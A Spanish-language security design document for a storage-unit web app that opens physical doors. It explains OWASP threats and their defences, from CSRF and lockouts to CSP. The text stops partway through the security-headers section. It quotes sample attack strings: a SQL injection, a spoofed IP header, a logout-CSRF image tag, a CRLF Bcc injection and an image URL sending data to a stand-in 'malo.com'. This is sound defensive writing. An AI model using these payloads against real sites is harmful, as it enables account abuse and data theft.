# Seguridad de la web — qué se hace y por qué

> Documento para **entender** la seguridad de la web, no solo para saber que "está puesta".
> Cada apartado tiene: la **amenaza** (con su nombre en OWASP Top 10 2021 y su número CWE, para buscarla), **cómo lo hacemos**, **por qué así** y **cómo comprobarlo tú**.
>
> Se va ampliando paso a paso. Al final está la lista de lo que **falta**.

**Índice**
0. [Antes de nada: qué protegemos y de quién](#0-antes-de-nada-qué-protegemos-y-de-quién)
1. [Solo se publica `web/` (exposición de archivos)](#1-solo-se-publica-web-exposición-de-archivos) ← **paso 1, hecho**
2. [Contraseñas](#2-contraseñas)
3. [Login: no revelar qué cuentas existen](#3-login-no-revelar-qué-cuentas-existen)
4. [Login: bloqueo por fuerza bruta](#4-login-bloqueo-por-fuerza-bruta) ← **paso 7 (4.1), hecho**
5. [Recuperar la contraseña](#5-recuperar-la-contraseña)
6. [Sesiones](#6-sesiones)
7. [Control de acceso (quién puede hacer qué)](#7-control-de-acceso-quién-puede-hacer-qué)
8. [CSRF](#8-csrf) ← **paso 3 (8.1), hecho**
9. [Inyección SQL](#9-inyección-sql)
10. [XSS](#10-xss)
11. [Inyección de cabeceras en el correo](#11-inyección-de-cabeceras-en-el-correo)
12. [Secretos (contraseñas y tokens del servidor)](#12-secretos-contraseñas-y-tokens-del-servidor)
13. [Mínimo privilegio en la base de datos](#13-mínimo-privilegio-en-la-base-de-datos)
14. [Errores y registro](#14-errores-y-registro)
15. [Cabeceras de seguridad](#15-cabeceras-de-seguridad) ← **paso 2, hecho**
16. [Lo que falta (próximos pasos)](#16-lo-que-falta-próximos-pasos)

---

## 0. Antes de nada: qué protegemos y de quién

Esto es un **modelo de amenazas** en pequeño. Sirve para decidir qué es importante y qué no.

**Qué protegemos (activos):**
| Activo | Por qué importa |
|---|---|
| **Las puertas** de los trasteros | Es lo más grave: esta web abre puertas **físicas**. Un fallo = alguien entra en un trastero ajeno |
| Las **cuentas** (cliente y admin) | Con la del admin se pueden dar permisos sobre cualquier puerta |
| Los **datos personales** (nombre, email, historial con IP) | RGPD: la empresa responde de ellos |

**De quién:**
- Cualquiera de **internet**: la web está publicada por un túnel.
- Un **cliente curioso o malicioso**: tiene cuenta y puede intentar abrir puertas que no son suyas.
- **Otra web** que intente usar la sesión abierta de un usuario (CSRF, apartado 8).

**Idea clave — defensa en profundidad:** el navegador **nunca** habla con Node-RED ni con la BD. Todo pasa por PHP, que lo comprueba todo:

```
Navegador ──▶ web/api/abrir.php ──▶ Node-RED ──▶ PLC ──▶ cerradura
 (no se fía     comprueba usuario,    (red interna,
  de nada)      puerta y permiso;     con token que solo
                apunta en accesos     conoce el servidor)
```
Aunque alguien manipule el JavaScript o mande peticiones a mano, la decisión de abrir la toma **el servidor**.

---

## 1. Solo se publica `web/` (exposición de archivos)

**Amenaza:** *A05 Security Misconfiguration* · CWE-538 (archivos con información sensible accesibles).
Si el servidor publica una carpeta, **todo** lo que hay dentro se puede pedir por URL. Antes, los `.sql` estaban en `web/database/` y cualquiera podía descargarlos:

```
http://localhost:8000/database/datos_prueba.sql   → 200 (se descargaba)
```
Eso daba a un atacante la **estructura completa de la BD** (tablas, columnas, qué se guarda) y los usuarios de prueba. Es información para preparar otros ataques (reconocimiento).

**Cómo lo hacemos (paso 1, hecho):** la carpeta se ha movido a `TRASTEROS_WEB/database/`, **fuera** de `web/`. El servidor solo publica `web/` (en local: `php -S … -t web`; en el servidor real, la raíz del sitio es `web/`).

```
TRASTEROS_WEB/
├── database/      ← NO se publica (SQL)
├── herramientas/  ← NO se publica (scripts de terminal)
├── simulador/     ← NO se publica (solo desarrollo)
└── web/           ← lo ÚNICO que se publica
```

**Por qué así:** es la defensa más simple y robusta. Lo que no está en la carpeta pública **no se puede pedir**, sin depender de reglas de Apache/Nginx que se pueden olvidar o configurar mal. Es el mismo motivo por el que las herramientas y el simulador ya estaban fuera.

**Cómo comprobarlo:**
```bash
curl -s -o /dev/null -w "%{http_code}\n" http://localhost:8000/database/datos_prueba.sql
```
Antes: `200`. Ahora: `404`.

**Lo que queda de este tema:** `web/includes/` sigue siendo pública (son piezas PHP que usan las páginas). Al ser `.php`, el servidor **los ejecuta** y no enseña su código, así que no se filtran contraseñas. Aun así, nadie debería poder llamarlos sueltos: se bloqueará en la configuración del servidor (ver apartado 16).

---

## 2. Contraseñas

**Amenaza:** *A02 Cryptographic Failures* · CWE-256/CWE-916 (contraseñas guardadas en claro o con un hash débil).
Si alguien roba la BD (copia de seguridad perdida, inyección SQL, servidor comprometido), no debe poder leer las contraseñas, porque la gente **las reutiliza** en otros sitios.

**Cómo lo hacemos:**
- `password_hash($password, PASSWORD_DEFAULT)` al guardar y `password_verify()` al comprobar.
- Mínimo 8 caracteres para las nuevas (`PASSWORD_MINIMO` en `includes/funciones.php`).

**Por qué así:**
- `PASSWORD_DEFAULT` hoy es **bcrypt**: es un hash **lento a propósito** (coste ajustable). Un atacante con la BD prueba miles de contraseñas por segundo en vez de miles de millones (como pasaría con MD5 o SHA-256).
- Lleva **sal** aleatoria incluida: dos usuarios con la misma contraseña tienen hashes distintos, y las *rainbow tables* (tablas precalculadas) no sirven.
- `password_verify()` compara en tiempo constante.
- El código de recuperación (apartado 5) se guarda **igual**, con hash.

**Cómo comprobarlo:**
```sql
SELECT email, LEFT(password_hash, 7) FROM usuarios;   -- empieza por $2y$10$ = bcrypt, coste 10
```

---

## 3. Login: no revelar qué cuentas existen

**Amenaza:** *A07 Identification and Authentication Failures* · CWE-204 (respuestas distintas que revelan información; "enumeración de usuarios").
Si la web dijera "ese email no existe" o "contraseña incorrecta", un atacante sabría **qué emails son clientes**, y luego los atacaría solo a ellos (fuerza bruta, phishing).

**Cómo lo hacemos:**
- Login: siempre el mismo mensaje, `Email o contraseña incorrectos.` (`web/index.php`).
- Recuperar contraseña: siempre `Si ese email está registrado, te hemos enviado un código`, exista o no (`web/recuperar.php`).
- El bloqueo por intentos (apartado 4) funciona **igual** con emails que no existen.

**Limitación conocida:** cuando el email existe, la respuesta tarda un poco más (calcula hashes y envía el correo). Midiendo tiempos se podría distinguir (*timing attack*). Para esta web es aceptable; se podría igualar haciendo el mismo trabajo en los dos casos.

---

## 4. Login: bloqueo por fuerza bruta

**Amenaza:** *A07* · CWE-307 (no limitar los intentos de autenticación).
Sin límite, un programa puede probar miles de contraseñas contra una cuenta.

**Cómo lo hacemos** (`web/index.php`, tabla `bloqueos_login`):
- Cada fallo se apunta **por email**. Con **5 fallos seguidos** → ese email queda **bloqueado 15 minutos**.
- Mientras está bloqueado **no se comprueba ni la contraseña** (aunque sea la buena). Así el atacante no puede seguir probando ni saber si acertó.
- Al bloquearse se **avisa por correo al dueño** de la cuenta (una sola vez por bloqueo).
- Se desbloquea solo a los 15 min, al entrar bien o al recuperar la contraseña.

**Por qué así:**
- 5 intentos cada 15 min ≈ 480 al día: inútil para adivinar una contraseña decente.
- Por email (y no por usuario) para no revelar qué cuentas existen (apartado 3).
- El aviso al dueño convierte un ataque silencioso en algo que **se ve**.

**Contrapartida (decisión consciente):** quien conozca el email de un cliente puede bloquearle la cuenta 15 min a propósito (pequeña denegación de servicio). Es el precio habitual de este tipo de bloqueo; el cliente recibe el aviso y puede entrar con "¿La has olvidado?".

### 4.1 Límite por IP (paso 7, hecho)

**Amenaza:** *A07* · CWE-307, en su variante ***password spraying***.
El bloqueo por email protege **una** cuenta de **muchos** intentos. Pero el atacante puede darle la vuelta: probar **una** contraseña muy típica (`123456`, `Verano2026`…) en **muchas** cuentas. Cada cuenta recibe un solo fallo y su bloqueo nunca salta. Con 100 emails y 3 contraseñas típicas, alguna cae. Lo mismo pasa con el *credential stuffing*: probar parejas email/contraseña filtradas de otras webs, una por cuenta.

**Cómo lo hacemos** (`web/index.php`, tabla `bloqueos_ip`):
- Cada fallo de login se apunta **también por IP**, con el email que sea.
- **20 fallos en 15 min** desde una IP → esa IP no puede intentar entrar **con ningún email** durante 15 min. Tampoco se mira la contraseña.
- Se comprueba **antes** que el bloqueo por email. Mismo patrón que `bloqueos_login`: `INSERT … ON DUPLICATE KEY UPDATE`, sin `DELETE`.

**Decisiones y por qué:**
| Decisión | Por qué |
|---|---|
| 20 y no 5 | Detrás de una IP puede haber mucha gente: una oficina, o un operador móvil que pone a miles de clientes detrás de la misma IP (CG-NAT). No queremos bloquear a quien solo se equivoca |
| Al entrar bien **no** se pone a 0 | Si se reiniciara, un atacante con **una cuenta propia** haría 19 intentos contra otras, entraría con la suya (contador a 0), otros 19… y nunca se bloquearía. Se deja que caduque solo |
| Sin aviso por correo | No hay un "dueño" de una IP al que avisar |

**El problema del túnel, y por qué no vale cualquier cabecera.**
`REMOTE_ADDR` es la IP de quien está **conectado** al servidor. No se puede falsificar, porque la pone la propia conexión TCP. Pero detrás de un túnel quien se conecta es **el túnel**, así que todas las visitas tendrían la misma IP. Un solo atacante bloquearía el login **a todos los clientes a la vez**.
El túnel añade la IP real en una cabecera (Cloudflare: `CF-Connecting-IP`). El problema es que **las cabeceras las escribe quien hace la petición**:
```bash
curl -H "CF-Connecting-IP: 8.8.8.8" ...   # cualquiera puede mandar esto
```
Si la web se la creyera siempre, el atacante mandaría una IP inventada distinta en cada intento y **nunca** se bloquearía. Además, falsearía la IP que queda en el historial de accesos (CWE-348: usar una fuente menos fiable; CWE-290: suplantación).

**Solución:** `ip_cliente()` en `includes/funciones.php`:
```php
if (in_array($ip, $proxies, true) && !empty($_SERVER[$cabecera])) {   // ¿viene del TÚNEL?
    $real = trim($_SERVER[$cabecera]);
    if (filter_var($real, FILTER_VALIDATE_IP) !== false) {           // ¿es una IP de verdad?
        $ip = $real;
    }
}
```
- La cabecera **solo** se cree si la conexión viene de una IP del túnel (`PROXY_IPS` en `config.php`). Así solo el túnel puede usarla, y el túnel la **sobrescribe** con la IP real (no deja pasar la que mande el visitante).
- Si no es una IP válida, se ignora. Así no se guarda basura (ni un `<script>`) en la BD.
- `PROXY_IPS` vacío (lo normal sin túnel, y en local) = **nunca** se cree ninguna cabecera.
- La misma función apunta ahora la IP en `accesos` (`api/abrir.php`). Antes, detrás del túnel, el historial habría tenido la IP del túnel en todas las filas.

**Cómo comprobarlo** (hecho, en local):
| Prueba | Resultado |
|---|---|
| 20 fallos con 20 emails distintos | Los 20: "Email o contraseña incorrectos" |
| Intento 21, con otro email | "Demasiados intentos fallidos desde tu conexión" ✅ |
| Javi con **su contraseña buena**, desde esa IP | Bloqueado también ✅ |
| Mandar `CF-Connecting-IP: 8.8.8.8` sin túnel configurado | Se ignora, sigue bloqueado ✅ |
| **Con** el túnel configurado (`::1`) y la cabecera `8.8.8.8` | Entra (es otra IP) y `accesos` guarda `8.8.8.8` ✅ |
| Con túnel y la cabecera `<script>` | Se ignora y se usa la IP del túnel ✅ |

**Límites conocidos** (para el trabajo del máster):
- Un atacante con **muchas IPs** (una *botnet*, proxies residenciales) reparte los intentos y no llega a 20 en ninguna. Contra eso hacen falta otras capas: un CAPTCHA tras varios fallos, la protección anti-bots del propio túnel o un segundo factor (2FA).
- En **IPv6** cada usuario suele tener millones de direcciones (un /64 entero), así que se puede cambiar de IP sin esfuerzo. Lo correcto sería contar por bloque /64. Hoy casi todo el tráfico de esta web será IPv4, así que se deja apuntado.
- ✅ `recuperar.php` también tiene límite por IP (apartado 5): 10 peticiones en 15 minutos, en su propia tabla.

---

## 5. Recuperar la contraseña

**Amenaza:** *A07* · CWE-640 (mecanismo de recuperación débil).
Es una "puerta trasera" oficial: si es débil, se salta todo lo anterior.

**Cómo lo hacemos** (`web/recuperar.php`):
| Medida | Por qué |
|---|---|
| Código de 6 cifras con `random_int()` | Es un generador **criptográficamente seguro** (CSPRNG). `rand()` o `mt_rand()` se pueden predecir |
| **Nuevo cada vez**, y pedir otro anula el anterior | No hay códigos viejos vivos |
| Guardado **con hash** (`password_hash`) | Quien lea la BD no puede usar códigos en curso |
| Caduca en **15 min** y es de **un solo uso** (se borra al usarlo) | Ventana de ataque mínima |
| Máximo **5 fallos** por código | 6 cifras = 1.000.000 combinaciones; con 5 intentos la probabilidad de acertar es 0,0005 % |
| **1 minuto** entre peticiones | Nadie puede usar la web para llenar de correos a un cliente |
| **Límite por IP**: 10 peticiones en 15 min (códigos pedidos + códigos mal escritos), tabla `peticiones_recuperar` | Impide (1) pedir códigos para **cientos de emails distintos** y usar el correo de la empresa para mandar spam, que acabaría en las listas negras y sus correos dejarían de llegar; y (2) pedir código tras código para el **mismo** email e ir probando números. Se cuenta exista el email o no (si no, se notaría cuáles existen). Va en una tabla aparte de `bloqueos_ip`, para que pedir códigos no bloquee el login |
| El email del paso 2 sale de la **sesión**, no del formulario | No se puede cambiar a mano para probar códigos contra otra cuenta |
| Mismo mensaje exista o no el email | Apartado 3 |
| Al cambiarla, se desbloquea el login | Ha demostrado ser el dueño del correo |

---

## 6. Sesiones

**Amenazas:** *A07* · CWE-384 (fijación de sesión), CWE-1004/CWE-614 (cookie sin `HttpOnly`/`Secure`), CWE-613 (la sesión no caduca).
La cookie de sesión **es** la identidad del usuario mientras está dentro: quien la robe entra sin contraseña.

**Cómo lo hacemos** (`web/includes/sesion.php`, `web/index.php`):
| Medida | Contra qué |
|---|---|
| `session_regenerate_id(true)` al hacer login | **Fijación de sesión**: el atacante no puede "regalar" un ID de sesión conocido a la víctima y usarlo cuando ella entre |
| Cookie `HttpOnly` | El JavaScript no puede leerla: aunque se colara un script (XSS), no podría robar la sesión |
| Cookie `Secure` (automático con HTTPS) | La cookie solo viaja cifrada |
| Cookie `SameSite=Lax` | El navegador no la envía en peticiones POST que vienen de otras webs (ayuda contra CSRF) |
| Caduca tras **2 h sin uso** (y al cerrar el navegador) | Un ordenador compartido que se queda abierto no deja la cuenta abierta para siempre |
| "Mantener la sesión iniciada" = **30 días**, solo si el usuario lo marca | Comodidad, a elección del usuario |
| Logout: vacía la sesión, la destruye y borra la cookie (`sesion_cerrar()` en `sesion.php`). Solo por POST con token (apartado 8.1) | No queda nada reutilizable |
| En cada página se relee el usuario de la **BD** | Si el admin lo suspende, se le echa en el siguiente clic (la sesión no es una "foto" eterna) |

---

## 7. Control de acceso (quién puede hacer qué)

**Amenaza:** *A01 Broken Access Control* (el nº 1 del OWASP Top 10) · CWE-639 (IDOR: acceder a un recurso cambiando su id), CWE-285.
El ataque típico aquí: un cliente cambia el id de la puerta en la petición para **abrir un trastero ajeno**.

**Cómo lo hacemos:**
- `includes/solo_usuario.php` y `includes/solo_admin.php` van **lo primero** en cada página. Sin sesión válida (o sin rol admin) → fuera, y no se ejecuta nada más (`exit`).
- **`api/abrir.php`** no se fía del navegador. Antes de abrir comprueba en la BD: **usuario activo + puerta activa + permiso vigente de ESE usuario sobre ESA puerta**. Si falla algo, no abre.
- **Cada intento** (bien o mal) queda en `accesos`, con fecha e IP: queda registrado si alguien prueba puertas ajenas.
- Los **admins solo se crean por terminal** (`herramientas/crear_admin.php`): desde la web no hay forma de convertirse en admin.
- Ocultar el enlace "Panel de administración" a los clientes es solo estética: la protección real es `solo_admin.php` en el servidor.

**Por qué así:** la regla de oro es que **el cliente puede mandar cualquier cosa**. Toda comprobación de permisos tiene que estar en el servidor, en el momento de la acción.

---

## 8. CSRF

**Amenaza:** *A01* · CWE-352 (Cross-Site Request Forgery).
El admin tiene la sesión abierta y visita otra web. Esa web, por debajo, envía un formulario a **nuestro** panel ("suspender a todos los usuarios"). El navegador adjunta la cookie del admin, y sin protección el servidor creería que lo ha pedido él.

**Cómo lo hacemos** (`web/includes/csrf.php`):
- Un **token** de `random_bytes(32)` (aleatorio seguro) se guarda en la sesión y va oculto en **cada formulario** (`csrf_campo()`) y en las llamadas a `api/abrir.php`.
- Al recibir un POST, lo primero es `csrf_comprobar()`. Si no coincide → `400` y no se hace nada.
- Se compara con `hash_equals()`, en tiempo constante: no se puede adivinar el token midiendo cuánto tarda en fallar.

**Por qué funciona:** la otra web **no puede leer** nuestras páginas (lo impide la política de mismo origen del navegador), así que no conoce el token. `SameSite=Lax` (apartado 6) es una segunda capa.

**Cómo comprobarlo:**
```bash
curl -s -o /dev/null -w "%{http_code}\n" --data "accion=pedir_codigo&email=x@x.com" http://localhost:8000/recuperar.php
```
→ `400`: sin token no se acepta.

### 8.1 Cerrar sesión solo por POST con token (paso 3, hecho)

**Amenaza:** *A01* · CWE-352 (CSRF de logout).
Antes, "Cerrar sesión" era un enlace normal: `<a href="logout.php">`. Un enlace es una petición **GET**, y un GET lo puede lanzar **cualquier** web sin que te enteres. Basta con que una página (o un correo, o un comentario en un foro) tenga:
```html
<img src="https://trasteros.empresa.es/logout.php">
```
El navegador intenta "cargar la imagen", manda tu cookie, y te cierra la sesión.

**¿Por qué importa si "solo" te echa?**
- Es **molesto** (denegación de servicio pequeña): un cliente en la puerta del trastero, sin poder abrir, porque lo echan una y otra vez.
- Es la pieza que falta en ataques más elaborados: echarte y llevarte a un login falso (*phishing*), o encadenarlo con una **fijación de sesión** (meterte en la cuenta del atacante sin que te des cuenta).
- Y es una regla general de HTTP: **GET solo lee, nunca cambia nada**. Lo que cambia algo (cerrar sesión, borrar, guardar) va por **POST con token**.

**Cómo lo hacemos:**
- En los dos menús, "Cerrar sesión" ahora es un **formulario POST** con el token CSRF y un `<button>` que se ve igual que los enlaces (clase `.boton-enlace` en `base.css`).
  ```php
  <form method="post" action="../logout.php">
      <?php csrf_campo(); ?>
      <button type="submit" class="menu-enlace menu-salir boton-enlace">Cerrar sesión</button>
  </form>
  ```
- `web/logout.php`:
  - Si **no hay nadie** dentro (la sesión ya caducó) → al login, sin error. Así no le sale "petición no válida" a quien pulsa el botón con la página abierta desde ayer.
  - Si es **POST** → `csrf_comprobar()` y después `sesion_cerrar()`.
  - Si es **GET** → **no cierra nada**, solo manda a `index.php`, que al ver la sesión abierta devuelve al usuario a su panel.
- El código que cierra la sesión pasa a ser una función, `sesion_cerrar()`, en `includes/sesion.php`. Hacía falta porque `solo_usuario.php` mandaba a `logout.php` (con un GET) para **echar a un usuario suspendido**: con el cambio eso dejaría de funcionar y el suspendido se quedaría dentro. Ahora `solo_usuario.php` llama directamente a `sesion_cerrar()`.

**Ojo, un detalle que se ve en el máster:** al cambiar algo de seguridad hay que buscar **quién más usaba** lo que cambias. Aquí, arreglar el logout sin mirar `solo_usuario.php` habría abierto un fallo peor (usuarios suspendidos que siguen dentro) que el que se cerraba.

**Cómo comprobarlo** (hecho):
| Prueba | Resultado |
|---|---|
| GET a `logout.php` con sesión abierta | Redirige, **sigue dentro** ✅ |
| POST sin token | `400`, **sigue dentro** ✅ |
| POST con token (el botón) | Sesión cerrada, `usuario/` manda al login ✅ |
| POST sin sesión | Al login, sin error ✅ |
| Suspender al usuario con la sesión abierta | En el siguiente clic, fuera. Aunque se le reactive, su cookie antigua ya no sirve ✅ |

---

## 9. Inyección SQL

**Amenaza:** *A03 Injection* · CWE-89.
Si se pegara lo que escribe el usuario dentro de la consulta, alguien podría escribir `' OR 1=1 --` en el email y cambiar la consulta: entrar sin contraseña, leer toda la BD…

**Cómo lo hacemos:** **todas** las consultas con datos de fuera son **sentencias preparadas** (PDO):
```php
$consulta = $pdo->prepare('SELECT ... FROM usuarios WHERE email = ?');
$consulta->execute([$email]);   // el dato viaja APARTE de la consulta
```
Además, `PDO::ATTR_EMULATE_PREPARES => false` (en `config.php`): la preparación la hace **MariaDB de verdad**, no PHP simulándola.

**Por qué así:** con sentencias preparadas, la BD recibe primero la **estructura** de la consulta y después los **datos**. Un dato nunca puede convertirse en código SQL, escriba lo que escriba el usuario. Es la solución de raíz; "limpiar" la entrada a mano siempre deja huecos.

---

## 10. XSS

**Amenaza:** *A03 Injection* · CWE-79 (Cross-Site Scripting).
Si un cliente se pone de nombre `<script>…</script>` y la web lo pinta tal cual en el panel del admin, ese código se ejecutaría **en el navegador del admin**, con su sesión.

**Cómo lo hacemos:** todo lo que viene de la BD o del usuario se pinta con `htmlspecialchars()`:
```php
<?= htmlspecialchars($usuario['nombre']) ?>   // < se convierte en &lt;  → se ve, no se ejecuta
```
**Capas extra:** la cookie `HttpOnly` (apartado 6) impide que un script robe la sesión, y la **CSP** (apartado 15) bloquea cualquier script que no sea uno de nuestros archivos `.js`: aunque se colara un `<script>`, el navegador no lo ejecutaría.

---

## 11. Inyección de cabeceras en el correo

**Amenaza:** CWE-93 (CRLF injection).
Un correo es texto con cabeceras separadas por saltos de línea (`\r\n`). Si un dato llevara un salto de línea, se podría añadir una cabecera falsa, por ejemplo `Bcc: 1000 víctimas`, y usar nuestra web para **mandar spam** con el correo de la empresa.

**Cómo lo hacemos** (`web/includes/correo.php`): si el destinatario, el asunto o el nombre del remitente contienen `\r` o `\n`, **no se envía nada**. El nombre y el asunto van además codificados en base64 (`=?UTF-8?B?…?=`).

**Cómo comprobarlo:** `enviar_correo("x@y.com\r\nBcc: spam@z.com", …)` devuelve `false`.

---

## 12. Secretos (contraseñas y tokens del servidor)

**Amenaza:** *A05* · CWE-798 (credenciales en el código), CWE-200.

**Cómo lo hacemos:**
- Contraseña de la BD, token de Node-RED y contraseña del correo viven **solo** en `web/includes/config.php`, que está en `.gitignore` (**nunca** va a git). En git va la plantilla `config.ejemplo.php`.
- El **token de Node-RED solo lo conoce el servidor**. En la web anterior iba dentro del JavaScript, así que cualquiera podía verlo con F12 y abrir puertas directamente contra Node-RED. Por eso se recomienda **cambiarlo** al instalar.
- El correo usa una **contraseña de aplicación**, no la contraseña real del empresario: solo sirve para enviar, y él la puede revocar cuando quiera.
- Las herramientas de terminal **no muestran** las contraseñas (solo si están puestas y su longitud).

---

## 13. Mínimo privilegio en la base de datos

**Principio:** cada pieza tiene **solo** los permisos que necesita. Si la atacan, el daño queda limitado.

| Usuario de MariaDB | Puede | Por qué |
|---|---|---|
| `root` | Todo | Solo a mano, para administrar. **La web nunca lo usa** |
| `trasteros_web` (la web) | `SELECT`, `INSERT`, `UPDATE` | **Sin `DELETE`**: aunque hubiera una inyección SQL, no podría borrar el historial. Por eso "eliminar" = desactivar y el bloqueo de login pone contadores a 0 en vez de borrar filas |
| `grafana_ro` (cuando se monte) | Solo `SELECT` de `accesos`, `puertas` y de `usuarios` solo `id` y `nombre` | Grafana nunca puede leer `password_hash` ni el email |

Además, **la web** no puede modificar ni borrar `accesos`: solo añadir filas. Es un registro de auditoría fiable.

**Purga automática (RGPD, plazo de conservación).** La política de privacidad promete que el historial se guarda **1 año** y los intentos fallidos de login, solo lo justo. Para que sea verdad sin que nadie tenga que acordarse, hay un **evento de MariaDB** (`database/trasteros_schema.sql`, apartado 9):
- El procedimiento `purgar_datos_antiguos()` borra los `accesos` de hace más de 1 año y las filas de `bloqueos_login` y `bloqueos_ip` de hace más de 1 día (el bloqueo solo dura 15 min; son emails e IPs y no hay motivo para acumularlos: **minimización de datos**, RGPD art. 5.1.c y 5.1.e).
- El evento `purga_diaria` lo lanza cada día a las 4:00.
- **¿Por qué en la BD y no en PHP?** Para no romper el mínimo privilegio. Si la purga la hiciera la web, `trasteros_web` necesitaría `DELETE`, y una inyección SQL podría borrar el historial entero. El evento lo crea `root` y se ejecuta con sus permisos, **dentro** de MariaDB. La web sigue sin poder borrar ni lanzar la purga (comprobado: `DELETE command denied` y `execute command denied`).
- **Ojo:** MariaDB solo ejecuta eventos con `event_scheduler = ON` en su configuración (README, paso 2 de la instalación). Si se olvida, la purga no ocurre y la web estaría incumpliendo lo que dice. Por eso está en la lista de instalación.

**Prueba hecha:** se metieron accesos de hace 2 años, 366 días y 364 días, y bloqueos de hace 2 días y de hace 1 hora. Tras `CALL purgar_datos_antiguos()` quedaron solo el de 364 días y los bloqueos recientes.

### 13.1 Derecho de supresión: anonimizar en vez de borrar

**El problema.** El RGPD (art. 17) da derecho a pedir que se borren tus datos. Pero esta web **no borra** usuarios, a propósito:
- `trasteros_web` no tiene `DELETE` (mínimo privilegio, apartado 13).
- `accesos` apunta a `usuarios`. Si se borrara la fila, o se perdería el historial de seguridad de las puertas, o la BD no lo permitiría (clave foránea `RESTRICT`).

**La solución: anonimizar.** Se sustituyen los datos que identifican a la persona por otros que no identifican a nadie. Un dato **anónimo** deja de ser dato personal (considerando 26 del RGPD), así que se cumple la supresión sin perder las estadísticas.

**Cómo** (`web/admin/usuarios.php`, acción `anonimizar`):
| Dato | Queda así | Por qué |
|---|---|---|
| Nombre | `Usuario eliminado` | |
| Email | `eliminado-<id>@anonimo.invalid` | Tiene que ser único. `.invalid` es un dominio **reservado que nunca existe** (RFC 2606): imposible mandarle nada por error |
| Contraseña | Hash de 64 caracteres aleatorios que no se guardan | Nadie podrá entrar nunca con esa cuenta |
| Último acceso, código de recuperación | Vacíos | |
| IPs de su historial (`accesos.ip`) | `NULL` | Se conservan fecha, trastero y resultado: sirven para estadísticas y seguridad y ya no dicen quién era |
| Permisos vigentes | Se cierran (`fecha_fin = NOW()`) | |
| `anonimizado_en` | Fecha y hora | Marca la fila: ya no se puede **editar** ni **reactivar** (sería volver a ponerle datos) |

**Medidas para que no pase por error ni a quien no toca:**
- Solo **clientes** (nunca un admin) y solo si están **suspendidos**: hacen falta dos pasos.
- Aviso de confirmación que dice claramente que es **irreversible**.
- Las condiciones van **en el `WHERE` de la consulta**, no solo en los botones. Aunque alguien manipule el formulario con el id de un admin o de un cliente activo, la BD no lo toca.
- **Transacción** (`beginTransaction` → `commit`, o `rollBack`): los tres cambios (usuario, historial, permisos) se hacen todos o ninguno. Nunca queda "medio anonimizado".
- Es una acción del panel, así que lleva CSRF (apartado 8) y `solo_admin.php` (apartado 7).

**Qué NO cubre (honestidad, para el máster):**
- Las **copias de seguridad** antiguas siguen teniendo sus datos hasta que caduquen. Es aceptable si las copias tienen un plazo de vida y se documenta.
- Los **logs del servidor** (Apache/Nginx, `error_log`) pueden tener su IP. Deberían rotarse y borrarse (por ejemplo, a las pocas semanas).
- Su fila en `bloqueos_login` (si se equivocó al entrar) se borra sola en 1 día con la purga.
- La **pseudonimización** no es anonimización: si alguien pudiera volver a saber quién era (por ejemplo, cruzando la hora de sus aperturas con las cámaras), el dato seguiría siendo personal. En un trastero pequeño hay que tenerlo en cuenta.

**Prueba hecha:**
| Prueba | Resultado |
|---|---|
| Anonimizar a un cliente **activo** | Rechazado, sin cambios |
| Anonimizar a un **admin** | Rechazado |
| Anonimizar a un cliente suspendido | Hecho: nombre, email y hash cambiados, IP `NULL`, permiso cerrado |
| Anonimizarlo otra vez / reactivarlo / editarlo | Rechazado las tres |
| Los demás usuarios | Intactos |

---

## 14. Errores y registro

**Amenaza:** *A05* · CWE-209 (mensajes de error que revelan información interna).
Un error de PHP o de la BD en pantalla puede enseñar rutas, nombres de tablas o versiones.

**Cómo lo hacemos:**
- Al usuario se le enseña un mensaje neutro ("Ahora mismo no se puede acceder al sistema…").
- El detalle técnico va al **log de PHP** con `error_log()` (conexión a la BD, Node-RED, envío de correo).
- **Registro de seguridad:** `accesos` (cada intento de apertura, con IP), `bloqueos_login` (fallos de login por email) `peticiones_recuperar` (uso de "¿La has olvidado?" por IP) y `bloqueos_ip` (fallos por IP).

**Falta en el servidor:** `display_errors = Off` en `php.ini` (apartado 16).

---

## 15. Cabeceras de seguridad

Las **cabeceras HTTP** son líneas que el servidor manda **antes** de la página. El usuario no las ve, pero el navegador las obedece. Algunas sirven para decirle al navegador **qué no debe permitir** con nuestra página. Son baratas (unas líneas) y cierran ataques enteros.

**Dónde:** `web/includes/sesion.php`, bloque "0. CABECERAS DE SEGURIDAD". Como **todas** las páginas y la `api/` pasan por ese archivo, todas las llevan.

### 15.1 Clickjacking → `frame-ancestors 'none'` y `X-Frame-Options: DENY`
**Amenaza:** *A05* · CWE-1021.
Un atacante hace una web suya ("¡Gana un iPhone, mantén pulsado aquí!") y debajo, dentro de un **iframe invisible** (opacidad 0), carga **nuestra** web con la sesión del cliente. El cliente cree que pulsa el botón del atacante, pero está pulsando **"Mantén pulsado para abrir"** de su trastero. O el admin, sin darse cuenta, pulsa "Suspender" o "Dar permiso".
En esta web es especialmente serio, porque el botón abre **una puerta física**.

**Defensa:** se le dice al navegador que **nadie** puede meter nuestra web dentro de un iframe. Si alguien lo intenta, el navegador deja el iframe en blanco.
- `frame-ancestors 'none'` es la forma moderna (dentro de la CSP).
- `X-Frame-Options: DENY` es la antigua: se pone también, por si algún navegador viejo no entiende la CSP.

### 15.2 XSS: segunda capa → `Content-Security-Policy` (CSP)
**Amenaza:** *A03* · CWE-79.
La primera defensa contra XSS es `htmlspecialchars()` (apartado 10). Pero basta **un solo olvido** en una página para que alguien cuele un `<script>`. La CSP es el **cinturón además de los tirantes**: una lista blanca de lo que la página puede cargar. Lo que no está en la lista, el navegador lo bloquea.

| Directiva | Qué permite | Por qué |
|---|---|---|
| `default-src 'self'` | Por defecto, solo cosas de nuestro dominio | Regla general: lo no listado, solo de casa |
| `script-src 'self'` | Solo nuestros archivos `.js` | **Lo importante**: un `<script>` metido en el HTML (inline) **no se ejecuta**. Ni `onclick="…"` |
| `style-src 'self'` | Solo nuestros `.css` | Tampoco se aceptan estilos inline |
| `font-src 'self'` | Solo nuestra fuente (`assets/fonts/`) | Antes ponía los dos dominios de Google Fonts; al alojar la fuente en la web (apartado 15.4) se quitaron |
| `img-src 'self'` | Solo nuestras imágenes | Un atacante no puede usar `<img src="https://malo.com/?robo=…">` para sacar datos |
| `connect-src 'self'` | `fetch()` solo a nuestra `api/` | Un script colado no podría **enviar** datos a otro servidor |
| `form-action 'self'` | Los formularios solo se envían a nuestra web | Nadie puede cambiar un formulario para que mande la contraseña a otro sitio |
| `base-uri 'self'` · `object-src 'none'` | — | Cierra dos trucos clásicos (cambiar la base de los enlaces, plugins tipo Flash) |

